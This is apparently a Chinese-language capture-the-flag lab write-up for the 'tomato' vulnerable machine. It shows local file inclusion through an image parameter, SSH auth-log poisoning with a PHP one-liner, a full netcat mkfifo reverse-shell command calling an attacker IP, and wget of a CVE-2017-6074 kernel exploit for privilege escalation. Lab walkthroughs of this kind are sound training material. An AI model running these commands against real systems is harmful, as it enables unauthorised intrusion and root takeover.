# tomato靶场

# 信息收集

ip `192.168.164.159`

端口 21（ftp) 80（http） 2211（ssh）8888（http）账号密码登录

dirb 扫出文件夹antibot_image/

![](../../assets/1784550174713-03fb4aa4-8f14-4c7d-917-dd40ff54.png)

访问

![](../../assets/1784550254540-e3f31981-16f0-487b-8af-6ecb4d3d.png)

![](../../assets/1784550277234-526274c5-bbfd-43a2-9a2-282797c2.png)

  

info.php

![](../../assets/1784596485950-ab8afd29-c907-4e44-abf-e266b319.png)

源代码

![](../../assets/1784596532911-abfa7091-b3f2-4db2-8f7-d00567de.png)

  

`?image=/etc/passwd`

![](../../assets/1784596632342-b7814457-db38-464e-98a-cbdc7f42.png)

# 文件包含

包含日志

日志在常常在`/var/log`下

`/var/log/auth.log` 登录日志

# ssh尝试登录

tomato @ host -p 2211

将ssh用户名改成一句话木马，写入日志执行

`<?php>`

反弹shell

```
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.164.151 4444 >/tmp/f
```

```
python3 -c "import pty;pty.spawn('/bin/bash')"
```

# 内核提权

1. 看内核`uname -a`
2. 搜内核漏洞
3. 下载漏洞利用脚本并编译
4. 攻击机kali开http供靶机下载
5. 下载后执行`./CVE-2017-6074`

  

```
wget http://192.168.164.151:8000/CVE-2017-6074
```

## msf

msfvenom
